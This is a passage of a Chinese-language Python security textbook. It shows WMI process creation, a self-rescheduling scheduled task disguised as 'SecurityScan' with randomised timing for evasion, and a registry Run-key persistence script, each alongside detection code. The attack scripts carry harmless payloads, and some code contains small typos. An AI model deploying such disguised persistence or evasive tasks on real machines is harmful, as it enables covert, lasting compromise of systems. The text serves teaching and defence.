3. `AutorunDetection` 使用 `psutil` 库确定进程的 PID。修改代码以提供有关可疑进程的更多信息，例如其创建时间或父 PID。

# 第 3 章
## 实现代码执行

在[第 2 章](https://www.wiley.com/go/pythonforc ybersecurity)“获取初始访问权限”中，我们探讨了攻击者如何使用 Python 获得对目标环境的初始访问权限。本章重点在于利用此初始访问权限在目标系统上实现代码执行。

此目标由 MITRE ATT&CK 框架中的执行战术涵盖。[图 3.1](https://www.wiley.com/go/pythonforc ybersecurity) 显示了与此战术相关的 12 种技术和各种子技术。

![](img/9ee6ebb7ef7c03336437471946d072b1_64_0.png)

**图 3.1：** MITRE ATT&CK：执行

本章将深入探讨其中的两种技术：Windows 管理规范和计划任务/作业。以下各节中的代码示例将演示如何使用 Python 通过这些技术实现代码执行，以及防御者如何使用 Python 来检测和调查这些攻击。

本章的代码示例存档可在 [https://www.wiley.com/go/pythonforc ybersecurity](https://www.wiley.com/go/pythonforc ybersecurity) 找到，包含以下示例代码文件：

- WMIExecution.py
- WMIDetection.py
- TaskScheduler.py
- ScheduleTracker.py

## Windows 管理规范

Windows 管理规范 (WMI) 旨在简化系统管理员的工作。通过 WMI，管理员可以使用相同的命令来管理本地和远程（通过服务器消息块 (SMB) 和远程过程调用服务 (RPCS)）的机器。

WMI 对管理员来说可能是一个福音，但其丰富的功能集对网络犯罪分子来说也可能非常宝贵。使用 WMI，攻击者可以在本地或远程机器上实现代码执行，以及执行侦察和其他任务。

## 使用 WMI 执行代码

WMI 可以通过命令提示符和专用 Python 库直接访问。许多 WMI 命令也可以使用 Windows PowerShell 执行。

### WMIExecution.py

```python
import subprocess,wmi

def WMIProcessCreation(name):
    c = wmi.WMI()
    processID,returnValue = c.Win32_Process.Create(CommandLine=name)
    print("Process %s created with PID %d" % (name,processID))

def PSProcessCreation(name):
    command = ["powershell",
    "& { invoke-wmimethod win32_process -name create - argumentlist "
            "notepad.exe \n    | select ProcessId | % { $_.ProcessId } | Write-Host"
    "}"]
    p = subprocess.run(command,shell=True,capture_output=True)
    if p.returncode == 0:
        print("Process %s created with PowerShell, PID %s" %
              (name, p.stdout.decode("utf-8")))

command = "notepad.exe"
WMIProcessCreation(command)
PSProcessCreation(command)
```

代码示例 `WMIExecution.py` 使用 Python 的 `wmi` 库和 PowerShell 代码来实现代码执行。在这种情况下，目标是启动 `notepad.exe`，但任何有效的终端命令都可以通过这种方式启动。

### 使用 WMI 创建进程

在命令提示符下，输入 `wmic process call create "notepad.exe"` 将启动一个记事本实例。虽然我们可以直接使用 `os.system` 或 `subprocess` 来使用此命令，但 Python 也提供了一个 `wmi` 库，该库公开了此函数。

在前面的代码中，我们创建了一个名为 `c` 的 `wmi.WMI()` 实例。进一步调用 `c.Win32_Process.Create` 允许我们启动记事本进程。此调用返回生成进程的进程 ID (PID) 以及错误代码。

### 使用 PowerShell 启动进程

如前所述，我们可以使用 PowerShell 命令实现相同的目标。在这种情况下，没有 Python 库存在，因此我们需要使用 `subprocess.run` 调用 PowerShell。

在前面的代码示例中，`subprocess.run` 执行的命令包含几个通过管道链接在一起的不同命令。这些命令的各个部分执行以下操作：

- **powershell**：这是我们想要运行的终端命令。PowerShell 应该在系统路径上，因此我们只需按名称调用它，让 Windows 找到相应的可执行文件。
- **invoke-wimemethod win32_process**：此参数表明我们想要运行 PowerShell 的进程命令之一。
- **-name create**：这标识了我们想要执行的特定操作（进程创建）。
- **-argumentlist <name>**：我们向此 PowerShell 函数传递一个参数：我们希望在新进程中执行的命令（即运行记事本）。
- **select ProcessId**：这选择新运行进程的 `ProcessId` 属性 (pid)。
- **%{ $_.ProcessId}**：这获取管道中当前值（`ProcessId`）的值，并准备将其传递给 `Write-Host`。
- **Write-Host**：这将 `ProcessId` 的值打印到终端。

执行此命令将运行所需的进程并打印其进程 ID。`returncode` 为 `0` 表示 PowerShell 命令执行成功，并且我们的记事本实例已启动。

## 运行代码

现在我们已经探讨了 `WMIExecution` 的工作原理，运行它。这应该会产生类似于以下内容的输出：

```
>python WMIExecution.py
Process notepad.exe created with PID 19944
Process notepad.exe created with PowerShell
```

WMIExecution 尝试执行记事本两次，一次使用 Python 的 wmi 库，一次使用 PowerShell。之前的输出显示了两次成功的进程启动，并包含了使用 wmi 库启动的进程的 PID（19944）。

## 防御者的 WMI 事件监控

在上一节中，我们探讨了 WMI 可用于实现代码执行的两种方式。防御这种技术需要监控 WMI 事件的能力。

## WMIDetection.py

```python
import win32evtlog
import xml.etree.ElementTree as ET

server = "localhost"
logtype = "Microsoft-Windows-WMI-Activity/Trace"
flags = win32evtlog.EvtQueryForwardDirection
query = "*[System[EventID=23]]"

def GetEventLogs():
    q = win32evtlog.EvtQuery(logtype,flags,query)
    events = ()
    while True:
        e = win32evtlog.EvtNext(q,100,-1,0)
        if e:
            events = events + e
        else:
            break
    return events

def ParseEvents(events):
    for event in events:
        xml = win32evtlog.EvtRender(event,1)
        root = ET.fromstring(xml)
        path = './*}UserData/*}ProcessCreate/*}'
        name = root.findall(path+'Commandline')[0].text
        pid = root.findall(path+'CreatedProcessId')[0].text
        print("Process %s launched with PID %s" % (name,pid))

events = GetEventLogs()
ParseEvents(events)
```

`WMIDetection.py` 代码示例演示了如何使用 Windows 事件日志来检测 WMI 用于代码执行的情况。此代码识别进程创建事件，并输出可执行文件名和 PID。

## Windows 事件日志中的 WMI

在[第 2 章](第 2 章)中，我们查看了 Windows 安全日志，并用它来检测凭证填充攻击尝试。在本节中，我们需要查看一个不同的日志文件。

WMI 日志默认未启用。要启用必要的日志文件，请执行以下步骤：

1.  打开事件查看器。
2.  在“查看”菜单中，单击“显示分析和调试日志”。
3.  在侧边栏中，浏览到 `应用程序和服务日志\Microsoft\Windows\WMI Activity`。
4.  打开此文件夹以显示调试、操作和跟踪日志。
5.  右键单击“跟踪”，然后单击“启用日志”。

这将启用系统上的 WMI 日志记录。运行上一节的代码应会创建几个进程创建的日志条目，如[图 3.2](图 3.2)所示。这不是一个好的长期解决方案，因为它会迅速填满日志文件。但是，它对于调试很有用。

## 事件属性 - 事件 23，WMI-Activity

常规详细信息

● 友好视图 ○ XML 视图

- **系统**
  - **提供程序**
    - [ 名称] Microsoft-Windows-WMI-Activity
    - [ Guid] {1418ef04-b0b4-4623-bf7e-d74ab47bbdaa}
  - **事件ID** 23
  - **版本** 0
  - **级别** 4
  - **任务** 0
  - **操作码** 0
  - **关键字** 0x8000000000000000
  - **创建时间**
    - [ 系统时间] 2021-07-15T20:05:28.9839195Z
  - **事件记录ID** 12
  - **关联**
    - [ 活动ID] {fff4fdfe-4851-4e0e-add8-a9a8fc085e5e}
  - **执行**
    - [ 进程ID] 3764
    - [ 线程ID] 7528
  - **通道** Microsoft-Windows-WMI-Activity/Trace
  - **计算机** DESKTOP-R40BBJ1
  - **安全**
    - [ 用户ID] S-1-5-18
- **用户数据**
  - **ProcessCreate**
    - **关联ID** {00000000-0000-0000-0000-000000000000}
    - **组操作ID** 14257
    - **操作ID** 14256
    - **命令行** notepad.exe
    - **已创建进程ID** 8248
    - **已创建进程创建时间** 132708531289821108
    - **客户端计算机** DESKTOP-R40BBJ1
    - **客户端计算机完全限定域名** DESKTOP-R40BBJ1
    - **用户** DESKTOP-R40BBJ1\hepos
    - **客户端进程ID** 6276
    - **客户端进程创建时间** 132708531287824172
    - **是否本地** true

复制

关闭

**图 3.2**：WMI 事件日志条目示例

[图 3.2](图 3.2)中示例日志条目的 `UserData` 部分显示，我们正在查看一个进程创建的 WMI 日志条目，其事件 ID 为 23。此外，我们看到了在命令行中执行的命令（`notepad.exe`）和已创建进程的 PID（8248）。这为进一步调查和事件响应提供了起点。

## 在 Python 中访问 WMI 事件日志

既然我们已经查看了事件查看器中的示例日志，下一步就是在 Python 中访问相同的数据。为此，我们将像之前一样使用 `win32evtlog` 库，但我们将以不同的方式访问记录。原因是应用程序和服务日志无法通过我们之前使用的函数访问。

对于此示例，我们将使用 `EvtQuery` 函数来请求一组事件日志。此函数接受四个参数：

- **路径**：路径是我们要访问的日志文件的名称。对于 WMI 事件，这是 `Microsoft-Windows-WMI-Activity/Trace`。
- **标志**：与前面的示例一样，我们可以指定标志来定义我们希望如何搜索日志条目。我们将使用 `EvtQueryForwardDirection` 从最旧到最新执行顺序搜索。
- **查询**：查询定义了我们想要访问的日志，并基于我们在[图 3.2](图 3.2)中看到的日志条目结构。在这种情况下，我们想要事件 ID 为 23 的日志条目。为此，我们使用查询 `*[System[EventID=23]]`。
- **会话**：`会话` 的值可以指向远程计算机，也可以为本地计算机设置为 `None`。

执行查询会产生一组结果。但是，我们需要调用 `EvtNext` 来实际访问这些结果。此函数接受查询对象、要访问的结果数量、超时值（-1 表示无超时）和一个必须为 0 的标志作为输入。提取所有事件条目后，`GetEventLogs` 函数将它们返回给 `main` 函数。

## 处理事件日志 XML 数据

虽然 `EvtQuery` 和 `EvtNext` 函数可以使查询和处理事件数据更容易，但它们没有以易于阅读的格式提供数据。要访问日志条目中的数据，我们需要将它们转换为 XML 并提取相关字段。

要将日志条目转换为 XML，我们将使用 `win32evtlog` 中的 `EvtRender` 函数。然后，我们将使用 `xml.etree.ElementTree.fromstring` 函数将生成的 XML 字符串转换为可用格式。

[图 3.3](图 3.3) 显示了生成的 XML 对象的示例。

如[图 3.3](图 3.3)所示，XML 的结构与[图 3.2](图 3.2)中显示的示例完全相同。根 `Event` 节点有两个子节点：`System` 和 `UserData`。在 `UserData` 节点内是 `ProcessCreate`，我们可以在其中找到所需的数据：`Commandline` 和 `CreatedProcessId`。

```xml
<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-WMI-Activity" Guid="{1418ef04-b0b4-4623-bf7e-d74ab47bbdaa}" />
    <EventID>23</EventID>
    <Version>0</Version>
    <Level>4</Level>
    <Task>0</Task>
    <Opcode>0</Opcode>
    <Keywords>0x8000000000000000</Keywords>
    <TimeCreated SystemTime="2021-07-15T20:05:28.9839195Z" />
    <EventRecordID>12</EventRecordID>
    <Correlation ActivityID="{fff4fdfe-4851-4e0e-add8-a9a8fc085e5e}" />
    <Execution ProcessID="3764" ThreadID="7528" />
    <Channel>Microsoft-Windows-WMI-Activity/Trace</Channel>
    <Computer>DESKTOP-R40BBJ1</Computer>
    <Security UserID="S-1-5-18" />
  </System>
  <UserData>
    <ProcessCreate xmlns="http://manifests.microsoft.com/win/2006/windows/WMI">
      <CorrelationId>{00000000-0000-0000-0000-000000000000}</CorrelationId>
      <GroupOperationId>14257</GroupOperationId>
      <OperationId>14256</OperationId>
      <Commandline>notepad.exe</Commandline>
      <CreatedProcessId>8248</CreatedProcessId>
      <CreatedProcessCreationTime>132708531289821108</CreatedProcessCreationTime>
      <ClientMachine>DESKTOP-R40BBJ1</ClientMachine>
      <ClientMachineFQDN>DESKTOP-R40BBJ1</ClientMachineFQDN>
      <User>DESKTOP-R40BBJ1\hepos</User>
      <ClientProcessId>6276</ClientProcessId>
      <ClientProcessCreationTime>132708531287824172</ClientProcessCreationTime>
      <IsLocal>true</IsLocal>
    </ProcessCreate>
  </UserData>
</Event>
```

**图 3.3**：WMI 日志条目 XML

虽然 `ElementTree` 允许我们将 XML 字符串转换为可用格式，但它不允许按节点标签进行查询。我们需要相对于根访问 `Commandline` 和 `CreatedProcessId`，这可以通过使用 `root.findall()` 方法的 XML 查询来完成。这些 XML 查询分别是 `root.findall('./{*}UserData/{*}ProcessCreate/{*}Commandline')` 和 `root.findall('./{*}UserData/{*}ProcessCreate/{*}CreatedProcessId')`。这些函数调用返回与 XML “XPath” 搜索匹配的数组，然后我们需要索引第一个条目并检索文本。

访问这些值后，我们可以打印执行的命令和已创建进程的 PID。此信息可用于执行进一步调查或在需要时终止进程。

## 运行代码

`WMIDetection`的目标是识别通过`WMIExecution`或类似工具执行的WMI进程。回顾一下，运行`WMIExecution`会产生类似以下的输出：

```
>python WMIExecution.py
Process notepad.exe created with PID 19944
Process notepad.exe created with PowerShell
```

现在，尝试运行`WMIDetection`并观察输出。

```
>python WMIDetection.py
Process notepad.exe launched with PID 19944
Process notepad.exe launched with PID 9208
```

如图所示，`WMIDetection`正确识别了使用WMI Python库创建的进程，其PID为19944。它还检测到了使用PowerShell创建的进程，并确定了其PID，在本例中为9208。

## 计划任务/作业

当获取目标系统的访问权限时，攻击者可能没有直接执行其恶意代码的能力。他们的能力可能受到所利用漏洞类型及其存在的限制的制约。

绕过这些限制的一种方法是利用任务调度。定义计划任务不仅能使攻击者实现代码执行，还能通过打断攻击链来使取证调查复杂化。在某个时间点获得系统的初始访问权限，但仅在未定义（或随机）的时间间隔运行代码，使得将这两个事件联系起来变得更加困难。

## 调度恶意任务

Windows操作系统通过`schtasks`程序支持任务调度。在*nix系统上，`cron`程序提供类似功能，允许将任务安排在特定时间运行或按特定间隔重复运行。

### TaskScheduler.py

```python
import os, random
from datetime import datetime,timedelta

if os.system("schtasks /query /tn SecurityScan") == 0:
    os.system("schtasks /delete /f /tn SecurityScan")

print("I am doing malicious things")

filedir = os.path.join(os.getcwd(),"TaskScheduler.py")

maxInterval = 1
interval = 1+(random.random()*(maxInterval-1))
dt = datetime.now() + timedelta(minutes=interval)
t = "%s:%s" % (str(dt.hour).zfill(2),str(dt.minute).zfill(2))
d = "%s/%s/%s" % (str(dt.month).zfill(2),str(dt.day).zfill(2),dt.year)

os.system('schtasks /create /tn SecurityScan /tr "%s" /sc once /st %s /sd %s' % (filedir,t,d))
input()
```

所示的`TaskScheduler.py`代码示例演示了在Windows上使用`schtasks`来调度恶意任务。每次重复时，代码都会执行一些恶意功能，然后将自己安排在某个随机间隔后再次运行。

## 检查计划任务

一台普通的Windows机器有许多不同的计划任务，这意味着恶意任务很容易淹没在噪声中。然而，这仅在恶意任务不会做一些引人注目的事情时才成立，例如用自身的多个副本淹没计划任务列表。

在调度新的恶意任务之前，`TaskScheduler`会检查它是否已存在于任务列表中。这是通过调用`os.system`（允许在Windows命令提示符下运行代码）并使用命令`schtasks /query /tn SecurityScan`来完成的。此命令调用`schtasks`程序，声明要查询任务列表，并查找任务名称（`/tn`）为`SecurityScan`的任务。

如果此任务存在于列表中，则使用`schtasks /delete /f /tn SecurityScan`将其删除。在此命令中，`/f`标志会抑制确认警告，使命令能够静默完成。

## 调度恶意任务

在删除其任务的任何先前实例后，`TaskScheduler`执行其恶意功能（打印`I am doing malicious things`）。完成后，它开始调度任务的下一次迭代。

该代码设计为以固定最大值的随机间隔运行。这是通过命令`1 + (random.random() * (maxInterval-1))`计算的，该命令使用`random.random`创建一个介于0和1之间的值，并将其转换为介于1和最大值之间的范围。

如前面的代码所示，当值设置为1时，任务将每分钟运行一次，但此值可以增加。与定期运行的代码相比，随机间隔可以使恶意代码更难以预测和检测。

要使用`schtasks`调度任务，我们需要能够指定其运行时间。为此，我们可以使用Python `datetime`库中的`datetime.now()`和`timedelta`函数。`timedelta`函数允许我们将间隔转换为分钟，并将其添加到使用`datetime.now()`计算的当前时间。结果存储在`dt`中。

由此，我们可以使用字符串操作计算出确切的时间`t`和日期`d`。命令`"%s:%s" % (str(dt.hour).zfill(2), str(dt.minute).zfill(2))`创建一个包含两个由冒号分隔的字符串的字符串。这些值是通过从`dt`中提取小时和分钟值并将其格式化为两位数（即`08`而不是`8`）来计算的。结果将是一个像`08:45`这样的时间，日期通过类似的过程计算（格式为MM/DD/YYYY）。

计算出下一次迭代的日期和时间后，我们可以通过调用`schtasks`来调度任务。此调用使用以下参数：

-   `/create`：创建一个新任务
-   `/tn`：将任务名称指定为`SecurityScan`
-   `/tr`：指示在该时间运行的任务（我们的恶意文件）
-   `/sc`：定义任务应重复的频率（一次）
-   `/st`：设置任务应运行的时间
-   `/sd`：设置任务应运行的日期

运行此命令后，任务即被调度，恶意代码将在指定时间再次运行。

## 运行代码

`TaskScheduler`创建一个恶意计划任务。运行它以产生类似此处所示的输出：

```
>python TaskScheduler.py
ERROR: The system cannot find the file specified.
I am doing malicious things
SUCCESS: The scheduled task "SecurityScan" has successfully been created
```

输出的第一行是一个`ERROR`，指出系统找不到指定的文件。此错误是由检查计划任务是否已存在的检查产生的。由于它不存在，因此会产生此错误，但代码继续运行。

接下来是程序的恶意功能（打印`I am doing malicious things`），然后是`SUCCESS`消息。此消息表明任务已成功调度。

由于最大间隔设置为一分钟，任务的下一次迭代应很快发生。当它发生时，应产生类似以下的输出：

```
Folder: \nTaskName                Next Run Time
Status
=========================================
======================== =========
=======
SecurityScan            N/A
Running
SUCCESS: The scheduled task "SecurityScan" was successfully deleted.
I am doing malicious things
SUCCESS: The scheduled task "SecurityScan" has successfully been created
```

在此输出中，我们看到一个包含单个任务信息的表格：`SecurityScan`。我们的任务当前没有下一个运行时间，因为它被设置为仅运行一次。但是，一旦任务被成功删除并执行其恶意功能，程序就会将自己安排在将来再次运行。

`TaskScheduler`被设计为像真正的恶意软件样本一样无限期运行。要终止它，请在命令提示符下键入以下命令：`schtasks /delete /f /tn SecurityScan`。这与`TaskScheduler`用于终止其先前迭代的命令相同，它将从您的系统中删除计划任务。

## 面向防御者的任务调度

上一节讨论了攻击者如何使用计划任务来自动化在Windows（以及Linux）上执行恶意代码。另一方面，防御者可以监控计划任务，以识别和响应这种实现执行的手段。

### ScheduleTracker.py

import os, pathlib, subprocess

def CheckValidTask(creator, task):
    allowlist = ["Microsoft", "Mozilla", "Adobe Systems Incorporated"]
    extensions = [".exe", ".py", ".dll"]
    trusted = [creator for x in allowlist if creator.startswith(x)]
    executable = [task for ext in extensions if ext in task]
    if executable:
        exe = task.split(" ")[0]
        p = os.path.expandvars(exe).lower()
        if p.startswith(r"c:\windows\system32") or \
           p.startswith(r"c:\windows\system32"):
            return True
        else:
            return trusted
    else:
        return True

output = str(subprocess.check_output(
    "schtasks /query /v /fo csv /nh",
    shell=True)).split("\r\n")

results = [o.split(',') for o in output]

for res in results:
    result = [x.strip('"') for x in res]
    if len(result) > 8:
        name = result[1]
        creator = result[7]
        task = result[8]
        if not CheckValidTask(creator, task):
            print("%s, %s, %s" % (name, creator, task))

代码示例 `ScheduleTracker.py` 实现了此功能。与之前的示例一样，它使用 `schtasks` 来查看计划任务。然而，这段代码会遍历这些任务，寻找异常或潜在恶意行为的证据。

## 查询计划任务

在上一节中，我们看到 `schtasks` 的 `/query` 参数允许我们请求计划任务的信息。在那个例子中，我们寻找的是一个特定的、已知的任务名称（`SecurityScan`）。这个代码示例请求计划任务的完整列表。

之前，我们使用 `os.system` 来调用 `schtasks`，因为我们主要关心返回值。返回值为 0 表示任务存在，而非零值则表示在查找不存在的任务时出错。

在这个练习中，我们需要访问调用 `schtasks` 产生的任务列表。为了访问终端命令的输出，我们调用 `subprocess.check_output` 而不是 `os.system`。

我们对 `schtasks` 的调用也有所不同。现在，我们使用 `/v` 选项请求详细输出，用 `/fo csv` 指定 CSV 输出格式，并用 `/nh` 关闭表格标题。结果是一个条目列表（由 `\r\n` 分隔），其中包含逗号分隔的值。

我们通过几次调用 `split` 函数将这些值分开。第二次调用使用了 Python 列表推导式来完成，如命令 `results = [o.split(',') for o in output]` 所示。这是一种更紧凑、更高效的方式来编写以下代码：

```
results = []
for o in output:
    results = results + o.split(',')
```

## 识别可疑任务

提取计划任务条目列表后，我们遍历每个条目以寻找异常迹象。这包括为每个条目移除引号（使用另一个列表推导式）、提取任务创建者和指令，并将这些信息发送给 `CheckValidTask`。

`CheckValidTask` 函数使用几个不同的标准来判断一个任务是否应该被信任。第一个标准包括一个特定任务创建者的允许列表。如果任务是由 Microsoft、Mozilla 或 Adobe 创建的，那么它会自动被信任。这有助于简化列表，但存在遗漏伪造作者的任务的风险。

除了检查任务的作者，该函数还会查看任务描述。像上一节创建的任务一样，以调用可执行文件开头的任务比描述为 `COM Handler` 的任务更有可能是恶意的。

对于设计为运行可执行文件的任务，`CheckValidTask` 会测试该可执行文件是否位于 Windows System32 文件夹中（许多有效任务都位于此处）。这是通过扩展文件路径（以消除像 `%windir%` 或 `%SystemRoot%` 这样的变量）并将其与路径 `C:\Windows\System32` 进行比较来实现的。

如果一个任务包含可执行文件名且不在 `System32` 文件夹中，其有效性取决于其创建者是否在允许列表中。否则，该任务将被列为受信任。

## 运行代码

`TaskScheduler` 旨在创建一个名为 `SecurityScan` 的恶意计划任务。**运行** `ScheduleTracker` 应该会产生类似以下的输出：

```
>python ScheduleTracker.py
\G2MUpdateTask-S-1-5-21-524849353-310586374-791561826-1001, DESKTOP-R40BBJ1\hepos,
C:\Users\hepos\AppData\Local\GoToMeeting\19796\g2mupdate.exe

\G2MUploadTask-S-1-5-21-524849353-310586374-791561826-1001, DESKTOP-R40BBJ1\hepos,
C:\Users\hepos\AppData\Local\GoToMeeting\19796\g2mupload.exe

\Microsoft_Hardware_Launch_ipoint_exe, N/A, c:\Program Files\Microsoft Mouse and Keyboard Center\ipoint.exe

\Microsoft_Hardware_Launch_itype_exe, N/A, c:\Program Files\Microsoft Mouse and Keyboard Center\itype.exe

\Microsoft_Hardware_Launch_mousekeyboardcenter_exe, N/A, c:\Program Files\Microsoft Mouse and Keyboard Center\mousekeyboardcenter.exe

\SecurityScan, DESKTOP-R40BBJ1\hepos,
C:\Users\hepos\Documents\TaskScheduler.py
```

显示的许多结果都是良性的，但恶意的 `SecurityScan` 进程出现在最后一个条目中。结果还显示了任务的创建者和在下一个计划间隔要执行的命令。

## 总结

本章探讨了 MITRE ATT&CK 框架中的执行战术。更具体地说，我们研究了如何使用 Python 来利用和检测 Windows 上自动运行功能的使用，以及如何创建和识别计划任务。

在第一个示例中，一个 Python 脚本被捆绑到一个 PE 文件中，并设置为自动运行文件的目标。下一节演示了 Python 如何检测自动运行文件并识别它们启动的进程。

另外两个示例使用了 Windows 的 `schtasks` 程序进行任务自动化。第一个创建任务以随机间隔运行自身，而第二个则检查计划任务列表中的异常和潜在恶意条目。

## 建议练习

- 1. `WMIDetection` 使用 Windows 事件日志来识别使用 WMI 启动的进程的 PID。使用此 PID，利用 `psutil` 和其他 Python 库收集有关该进程和可执行文件的更多信息。
- 2. `TaskScheduler` 以随机间隔运行以使检测更加复杂。修改代码以添加额外的规避功能，例如更改目标可执行文件的名称和位置。
- 3. `ScheduleTracker` 学习潜在恶意任务的名称和目标。利用这些信息来了解更多关于该可执行文件及其当前执行状态的信息。

# 第四章
## 维持持久性

在[第3章](第3章)“实现代码执行”中，我们讨论了攻击者可以使用 Python 在目标系统上实现代码执行的一些方法。在本章中，我们将探讨如何使用 Python 通过持久性机制来帮助巩固这一立足点。

MITRE ATT&CK 框架的持久性战术描述了 19 种不同的技术来实现这一点，如[图 4.1](图 4.1)所示。

![img/9ee6ebb7ef7c03336437471946d072b1_84_0.png](img/9ee6ebb7ef7c03336437471946d072b1_84_0.png)

**图 4.1**：MITRE ATT&CK：持久性

在本章中，我们将探讨该战术下的启动或登录自动执行和劫持执行流技术。代码示例将演示修改 Windows 注册表如何导致代码在启动或登录时自动运行，以及如何修改 Windows `Path`。我们还将研究如何使用 Python 代码来检测这两种持久性技术。

本章的代码示例存档可在 [https://www.wiley.com/go/pythonforcybersecurity](https://www.wiley.com/go/pythonforcybersecurity) 找到，包含以下示例代码文件：

- `RegAutorun.py`
- `DetectRegistryAutorun.py`
- `ChangePath.py`
- `DetectPathModificationRegistry.py`
- `DetectPathModificationEvent.py`

## 启动或登录自动执行

在启动或用户登录时运行脚本的能力是操作系统的重要组成部分。任何操作系统都有一系列复杂的任务，使其能够从完全不活动状态过渡到功能齐全的计算机。

除了自身的程序外，操作系统还允许用户定义自己的脚本，这些脚本在启动或用户登录时运行。这些脚本可用于强制执行公司安全策略、显示隐私声明等。

然而，这种自动执行代码的能力对于在受损系统上实现持久性也很有价值。当你的计算机出现问题时，任何人问的第一个问题都是“你试过关机再开机吗？”如果恶意软件在重启或用户身份验证后自动运行，那么这无助于解决问题。

## 利用注册表自动运行

启动或登录自动执行技术可以通过多种方式实现。不同的操作系统有自己的实现方式，有些则提供多种不同的方法。

在Windows中，让程序在启动或用户登录时自动运行的一种方法是使用Windows注册表。Windows注册表存储了Windows操作系统及其上运行应用程序的配置信息。

这些配置数据中包含一组Windows自动运行键。存储在这些位置的值指向可执行文件或Shell脚本，这些文件会在每次启动或用户登录时运行一次或每次运行。

## RegAutorun.py

```python
import os, shutil, winreg

filedir = os.path.join(os.getcwd(),"Temp")
filename = "benign.exe"
filepath = os.path.join(filedir,filename)

if os.path.isfile(filepath):
    os.remove(filepath)

# Use BuildExe to create malicious executable
os.system("python BuildExe.py")

# Move malicious executable to desired directory
shutil.move(filename,filedir)

# Windows default autorun keys:
reghive = winreg.HKEY_CURRENT_USER
# HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run
# regpath = "SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
# HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunOnce
# regpath = "SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"

# reghive = winreg.HKEY_LOCAL_MACHINE
# HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run
regpath = "SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
# HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\RunOnce
# regpath = "SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"

# Add registry autorun key
key = winreg.OpenKey(reghive,regpath,0,access=winreg.KEY_WRITE)
winreg.SetValueEx(key,"SecurityScan",0,winreg.REG_SZ,filepath)
```

代码示例`RegAutorun.py`利用这些自动运行键来实现持久化。通过向其中一个自动运行键添加名为`SecurityScan`的值，相应的文件（一个从Python脚本转换而来的独立可执行文件）就被安排在未来执行。

## Windows注册表与自动运行键

Windows注册表可以使用内置的注册表编辑器工具进行查看和修改，该工具可以从“开始”菜单下的“Windows管理工具”中找到，或在命令提示符下输入`regedit`来启动。图4.2展示了注册表编辑器中Windows注册表的结构。

![图4.2：Windows注册表](img/9ee6ebb7ef7c03336437471946d072b1_89_0.png)

Windows注册表的组织方式类似于文件系统，其中注册表键表示为目录，值表示为文件。顶层键称为*配置单元*，这就是为什么缩写是`HKEY`（代表“hive key”）。

如**图4.2**所示，一个注册表键可以包含一个`Default`（未命名）值，以及可能的其他命名值和嵌套键。这些键的路径工作方式与文件系统相同，因此图4.2中显示的值`Path`的注册表路径为`Computer\HKEY_LOCAL_MACHINE\SOFTWARE\7-Zip`。

Windows操作系统有几个不同的位置存储自动运行键：

- `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
- `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`
- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`
- `HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`

正如底层键的名称所示，有些键表示程序应只执行一次，而其他键则应在每次系统启动或用户登录时执行。位于`HKEY_CURRENT_USER`（HKCU）中的键在登录时执行，而位于`HKEY_LOCAL_MACHINE`（HKLM）中的键在启动时运行。

图4.3展示了存储在`HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`中的值示例。

![图4.3：自动运行键示例](img/9ee6ebb7ef7c03336437471946d072b1_90_0.png)

如图所示，这些值中的大多数与合法的Windows功能相关，如`C:\Windows\System32`中的文件位置所示。最下面一个是用于控制鼠标按钮的应用程序，因此它也有在系统启动时运行的合法需求。

关于Windows自动运行键，最后需要注意的一点是，我们关注的是与当前用户账户相关的键，即位于`HKLM`和`HKCU`配置单元中的键。然而，系统上还有其他用户账户。

Windows注册表中的`HKEY_USERS`配置单元缓存了不同已登录用户账户和组的配置信息。图4.4展示了这个配置单元。

如图所示，各个账户由其Windows安全标识符（SID）表示。在图中，缓存在`HKEY_USERS\S-1-5-21-524849353-310586374-791561826-1001`中的信息与`HKEY_CURRENT_USER`中的信息属于同一个用户账户。

通过选择正确的SID，用户可以更改另一个用户的缓存注册表数据。这使得通过在`HKU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`和`HKU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce`添加值来为其他用户账户添加自动运行键成为可能。

![图4.4：HKEY_USERS注册表配置单元](img/9ee6ebb7ef7c03336437471946d072b1_92_0.png)

## 使用Python修改自动运行键

Python的`winreg`库使攻击者能够轻松地向注册表中的自动运行键添加值。在上面的代码示例中，大部分代码与将Python脚本转换为可执行文件以及选择要修改的自动运行位置有关。相关的两行代码如下：

```python
key = winreg.OpenKey(reghive, regpath, 0, access=winreg.KEY_WRITE)
winreg.SetValueEx(key, "SecurityScan", 0, winreg.REG_SZ, filepath)
```

第一行使用`winreg`的`OpenKey`函数创建一个指向注册表键的句柄。它接受四个参数：

- **key**：这接受一个现有的键或一个表示配置单元键（`HKEY`）的`winreg`常量。代码当前设置为使用`HKLM`的常量。
- **sub_key**：这是相对于前一个键的所需键的路径。目前设置为"`SOFTWARE\Microsoft\Windows\CurrentVersion\Run`"。
- **reserved**：这始终为`0`。
- **access**：这是所需的键访问级别。我们需要写入级别的访问权限，但也有其他选项可用。

使用`OpenKey`生成的键，代码可以调用`SetValueEx`来创建自动运行键。此函数接受五个参数：

- **key**：这是由`OpenKey`创建的键。
- **value_name**：这是要设置的值的名称。代码使用`SecurityScan`，类似于上一章中的计划任务。
- **reserved**：这始终为`0`。
- **type**：这是与值关联的数据的数据类型。根据Microsoft的文档（[https://docs.microsoft.com/en-us/windows/win32/sysinfo/registry-value-types](https://docs.microsoft.com/en-us/windows/win32/sysinfo/registry-value-types)），`REG_SZ`表示这是一个字符串。
- **value**：要保存的数据。这是应自动执行的程序或命令的路径。

## 运行代码

